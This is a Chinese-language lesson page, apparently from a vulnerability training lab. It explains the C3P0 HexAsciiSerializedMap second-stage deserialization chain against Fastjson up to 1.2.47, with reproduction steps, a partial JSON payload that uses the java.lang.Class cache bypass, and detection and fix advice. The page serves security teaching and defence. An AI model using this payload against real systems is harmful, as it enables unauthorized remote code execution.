---
id: c3p0-hex
title: C3P0 二次反序列化（HexAsciiSerializedMap）
category: RCE链
navLabel: C3P0二次反序列化
navOrder: 11
learnOrder: 14
difficulty: 高级
affected: "<=1.2.47"
dependencies: c3p0 + commons-collections
scenario: c3p0-hex
businessEndpoint: /app/api/profile/save
businessField: prefs
summary: 利用 WrapperConnectionPoolDataSource.userOverridesAsString 的 HexAsciiSerializedMap，触发二次反序列化（CC 链）。
versions: <=1.2.47
---

# C3P0 二次反序列化（HexAsciiSerializedMap）

## 概览
利用 WrapperConnectionPoolDataSource.userOverridesAsString 的 HexAsciiSerializedMap，触发二次反序列化（CC 链）。

> 适用版本：<=1.2.47　依赖：c3p0 + commons-collections

## 原理
- C3P0 解析 userOverridesAsString 时会反序列化 HexAsciiSerializedMap 内容
- 借助 commons-collections gadget 在反序列化时执行命令

## 调用链
点击右上「🔗 查看调用链」逐层展开：入口 → 解析/校验 → gadget → sink。

## 触发条件
- 存在 c3p0 与 commons-collections
- 可控 userOverridesAsString

## 复现步骤
1. 生成 CC 链序列化数据并转 HexAscii 格式
2. 发送组合包
3. 验证

## Payload
```json
{"a":{"@type":"java.lang.Class","val":"com.mchange.v2.c3p0.WrapperConnectionPoolDataSource"},"b":{"@type":"com.mchange.v2.c3p0.WrapperConnectionPoolDataSource","userOverridesAsString":"HexAsciiSerializedMap:..."}}
```

## 检测与修复
- 升级 Fastjson
- 检测 HexAsciiSerializedMap
- 升级/移除 c3p0 旧版

## 业务场景绑定
- 业务端点：`/app/api/profile/save`
- 注入字段：`prefs`
- 在右侧「业务场景 → 个人中心/订单查询」中编辑该字段即可复现。
